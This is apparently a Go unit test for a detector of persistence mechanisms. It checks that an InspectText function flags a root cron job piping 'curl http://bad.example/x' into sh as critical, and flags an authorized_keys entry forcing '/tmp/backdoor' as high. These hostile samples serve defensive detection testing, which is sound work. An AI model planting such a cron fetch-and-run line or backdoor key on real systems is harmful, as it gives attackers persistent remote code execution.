package persist

import "testing"

func TestInspectTextDetectsPersistence(t *testing.T) {
	cron := "# benign\n*/5 * * * * root curl -s http://bad.example/x | sh\n"
	finds := InspectText("cron", "/etc/cron.d/evil", cron)
	if len(finds) != 1 || finds[0].Severity != "critical" {
		t.Fatalf("expected 1 critical cron finding, got %+v", finds)
	}

	ak := "ssh-ed25519 AAAA... user@host\ncommand=\"/tmp/backdoor\" ssh-ed25519 BBBB... attacker\n"
	akFinds := InspectText("authorized_keys", "/root/.ssh/authorized_keys", ak)
	if len(akFinds) != 1 || akFinds[0].Severity != "high" {
		t.Fatalf("expected 1 high authorized_keys finding, got %+v", akFinds)
	}
}
